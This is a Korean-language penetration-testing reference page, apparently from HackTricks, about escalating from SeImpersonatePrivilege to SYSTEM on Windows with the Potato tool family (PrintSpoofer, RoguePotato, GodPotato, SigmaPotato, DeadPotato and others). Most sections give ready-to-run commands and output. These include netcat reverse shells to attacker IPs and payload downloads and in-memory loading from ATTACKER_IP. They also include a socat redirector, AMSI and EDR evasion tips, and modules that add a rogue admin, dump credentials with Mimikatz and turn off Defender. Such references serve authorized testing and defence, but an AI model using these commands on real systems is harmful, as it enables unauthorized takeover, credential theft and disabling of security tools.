# <span class="translation-source-anchor" id="roguepotato-printspoofer-sharpefspotato-godpotato"></span>로그포테이토, 프린트스푸퍼, 샤프Efs포테이토, 갓포테이토

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **Windows Server 2019 및 Windows 10 빌드 1809 이상에서는 JuicyPotato가 작동하지 않습니다.** 하지만 [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato)를 사용하면 **동일한 권한을 활용해 `NT AUTHORITY\SYSTEM`** 수준의 액세스 권한을 얻을 수 있습니다. 이 [블로그 게시물](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)에서는 `PrintSpoofer` 도구를 자세히 살펴봅니다. 이 도구는 JuicyPotato가 더 이상 작동하지 않는 Windows 10 및 Server 2019 호스트에서 가장 권한을 악용하는 데 사용할 수 있습니다.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> 2024~2025년에 자주 유지 관리되는 최신 대안은 SigmaPotato(GodPotato의 포크)입니다. 이 도구는 메모리 내/.NET 리플렉션 사용과 확장된 OS 지원을 추가합니다. 아래의 빠른 사용법과 참고 자료의 저장소를 확인하세요.

배경 정보와 수동 기법은 관련 페이지를 참조하세요:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>요구 사항 및 일반적인 주의 사항

다음 기법은 모두 아래 권한 중 하나를 가진 컨텍스트에서 가장 기능이 있는 권한 있는 서비스를 악용하는 방식에 의존합니다:

- SeImpersonatePrivilege(가장 흔함) 또는 SeAssignPrimaryTokenPrivilege
- 토큰에 이미 SeImpersonatePrivilege가 있다면 높은 무결성 수준은 필요하지 않습니다(IIS AppPool, MSSQL 등의 여러 서비스 계정에서 일반적).

권한을 빠르게 확인하려면:

```cmd
whoami /priv | findstr /i impersonate
```

운영 참고 사항:

- 셸이 SeImpersonatePrivilege가 없는 제한된 토큰으로 실행 중이라면(일부 환경의 Local Service/Network Service에서 흔함), FullPowers를 사용해 계정의 기본 권한을 복구한 다음 Potato를 실행하세요. 예: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- 프로세스 토큰은 동일한 서비스 계정 또는 로그온 세션의 다른 토큰보다 권한이 적을 수 있습니다. 일부 구성에서는 동일 세션의 명명된 파이프 클라이언트가 SeImpersonatePrivilege가 있는 다른 토큰을 노출할 수 있습니다. 하지만 서비스에 구성된 `RequiredPrivileges`와 `whoami /priv`는 서로 다른 것을 나타내며, 해당 토큰을 사용할 수 있다는 증거가 되지 않습니다. 가장 경로를 고려하기 전에 실제 토큰을 확인하세요.
- PrintSpoofer를 사용하려면 Print Spooler 서비스가 실행 중이어야 하며 로컬 RPC 엔드포인트(spoolss)를 통해 연결 가능해야 합니다. PrintNightmare 이후 Spooler를 비활성화한 강화 환경에서는 RoguePotato/GodPotato/DCOMPotato/EfsPotato를 사용하는 것이 좋습니다.
- RoguePotato를 사용하려면 TCP/135에서 OXID 확인자에 연결할 수 있어야 합니다. 송신 트래픽이 차단된 경우 리다이렉터/포트 포워더를 사용하세요(아래 예 참조). 사용 중인 빌드에서 지원하는 플래그를 확인하세요.
- EfsPotato/SharpEfsPotato는 MS-EFSR을 악용합니다. 파이프 하나가 차단된 경우 다른 파이프(lsarpc, efsrpc, samr, lsass, netlogon)를 시도하세요.
- RpcBindingSetAuthInfo 중 오류 0x6d3이 발생하면 일반적으로 RPC 인증 서비스를 알 수 없거나 지원되지 않는다는 뜻입니다. 다른 파이프/전송 방식을 시도하거나 대상 서비스가 실행 중인지 확인하세요.
- DeadPotato와 같은 ‘주방 싱크대식’ 포크에는 디스크에 접근하는 추가 페이로드 모듈(Mimikatz/SharpHound/Defender 비활성화)이 포함됩니다. 간소화된 원본에 비해 EDR 탐지 가능성이 높다는 점을 예상하세요.

## <span class="translation-source-anchor" id="quick-demo"></span>간단 데모

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- 현재 콘솔에서 대화형 프로세스를 생성하려면 -i를 사용하고, 한 줄 명령을 실행하려면 -c를 사용하세요.
- Spooler 서비스가 필요합니다. 비활성화되어 있으면 실패합니다.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

[상류 버전 사용법](https://github.com/antonioCoco/RoguePotato#usage)에서 `-e`는 명령을 지정하고, `-l`은 로컬 확인자 포트를 선택하며, 선택 사항인 `-c`는 CLSID를 선택합니다. COM 활성화로 실행 파일 경로가 이미 변경된 서비스를 시작하는 경우, 해당 서비스는 토큰 가장과 무관하게 변경된 명령을 실행할 수 있습니다. 관찰된 SYSTEM 권한 실행이 이 기법 때문이라고 판단하기 전에 서비스 구성을 확인하세요.

아웃바운드 135가 차단된 경우, 리다이렉터에서 socat을 사용해 OXID 확인자를 우회하세요:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato는 2022년 말 공개된 최신 COM 악용 기법으로, Spooler/BITS 대신 **PrintNotify** 서비스를 대상으로 합니다. 바이너리는 PrintNotify COM 서버를 인스턴스화하고 가짜 `IUnknown`을 끼워 넣은 다음, `CreatePointerMoniker`를 통해 권한 있는 콜백을 트리거합니다. PrintNotify 서비스(**SYSTEM**으로 실행 중)가 다시 연결되면, 프로세스는 반환된 토큰을 복제하고 제공된 페이로드를 모든 권한으로 실행합니다.<sup>[[13]](#references)</sup>

주요 운영 참고 사항:

* Print Workflow/PrintNotify 서비스가 설치되어 있으면 Windows 10/11 및 Windows Server 2012–2022에서 작동합니다(레거시 Spooler가 PrintNightmare 이후 비활성화된 경우에도 이 서비스는 존재합니다).
* 호출 컨텍스트에 **SeImpersonatePrivilege**가 있어야 합니다(IIS APPPOOL, MSSQL 및 예약된 작업 서비스 계정에서 일반적으로 보유).
* 직접 명령 또는 원래 콘솔에서 계속 작업할 수 있는 대화형 모드를 사용할 수 있습니다. 예:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* COM만 사용하는 방식이므로 명명된 파이프 리스너나 외부 리다이렉터가 필요하지 않습니다. 따라서 Defender가 RoguePotato의 RPC 바인딩을 차단하는 호스트에서 바로 대체 도구로 사용할 수 있습니다.

Ink Dragon 같은 공격자는 SharePoint에서 ViewState RCE를 얻은 직후 PrintNotifyPotato를 실행해 `w3wp.exe` 작업자 프로세스에서 SYSTEM으로 권한을 높인 다음 ShadowPad를 설치합니다.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

팁: 파이프 하나가 실패하거나 EDR이 차단하면 지원되는 다른 파이프를 시도하세요:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- SeImpersonatePrivilege가 있으면 Windows 8/8.1–11 및 Server 2012–2022에서 작동합니다.
- 설치된 런타임에 맞는 바이너리를 가져오세요(예: 최신 Server 2022에서는 `GodPotato-NET4.exe`).
- 초기 실행 수단이 시간 제한이 짧은 웹셸/UI라면 페이로드를 스크립트로 준비하고, 긴 인라인 명령 대신 GodPotato에 실행을 요청하세요.<sup>[[12]](#references)</sup>

쓰기 가능한 IIS 웹 루트에서 빠르게 준비하는 방법:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![이미지](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato는 기본적으로 RPC_C_IMP_LEVEL_IMPERSONATE를 사용하는 서비스 DCOM 개체를 대상으로 하는 두 가지 변형을 제공합니다. 제공된 바이너리를 빌드하거나 사용한 뒤 명령을 실행하세요:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato(GodPotato의 최신 포크)

SigmaPotato에는 .NET 리플렉션을 이용한 메모리 내 실행과 PowerShell 리버스 셸 도우미 같은 최신 기능이 추가되었습니다.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

2024~2025년 빌드(v1.2.x)의 추가 기능:
- 내장 리버스 셸 플래그 `--revshell`와 1024자 PowerShell 제한 제거를 통해, AMSI를 우회하는 긴 페이로드를 한 번에 실행할 수 있습니다.
- 리플렉션에 적합한 구문(`[SigmaPotato]::Main()`)과 간단한 휴리스틱을 교란하는 `VirtualAllocExNuma()` 기반의 기초적인 AV 회피 기법도 포함됩니다.
- .NET 2.0을 대상으로 컴파일된 별도의 `SigmaPotatoCore.exe`는 PowerShell Core 환경용입니다.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato(모듈을 추가한 2024년 GodPotato 재작업 버전)

DeadPotato는 GodPotato의 OXID/DCOM 가장 체인을 유지하면서 사후 침투 도우미 기능을 내장해, 추가 도구 없이도 운영자가 즉시 SYSTEM 권한을 획득하고 지속성 확보 및 정보 수집을 수행할 수 있게 합니다.<sup>[[15]](#references)</sup>

일반 모듈(모두 SeImpersonatePrivilege 필요):

- `-cmd "<cmd>"` — 임의의 명령을 SYSTEM 권한으로 실행합니다.
- `-rev <ip:port>` — 빠른 리버스 셸입니다.
- `-newadmin user:pass` — 지속성 확보를 위해 로컬 관리자 계정을 만듭니다.
- `-mimi sam|lsa|all` — Mimikatz를 내려받아 실행해 자격 증명을 덤프합니다(디스크에 흔적을 남기며 탐지되기 쉽습니다).
- `-sharphound` — SYSTEM 권한으로 SharpHound 수집을 실행합니다.
- `-defender off` — Defender 실시간 보호를 끕니다(탐지되기 매우 쉽습니다).

한 줄 명령 예시:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

추가 바이너리가 포함되어 있으므로 AV/EDR 경보가 더 많이 발생할 수 있습니다. 은밀성이 중요하다면 더 경량인 GodPotato/SigmaPotato를 사용하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [PrintSpoofer – Windows 10 및 Server 2019에서 가장 권한 악용하기](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [JuicyPotato는 이제 끝났나? 오래된 이야기, RoguePotato를 만나 보세요](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – 서비스 계정의 기본 토큰 권한 복원](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — WMP NTLM 유출 → NTFS 정션을 통한 웹 루트 RCE → FullPowers + GodPotato로 SYSTEM 권한 획득](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — LibreOffice 매크로 → IIS 웹셸 → GodPotato로 SYSTEM 권한 획득](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Ink Dragon 내부: 은밀한 공격 작전의 릴레이 네트워크와 내부 작동 방식 공개](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – 사후 공격 모듈이 내장된 GodPotato 재작업판](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
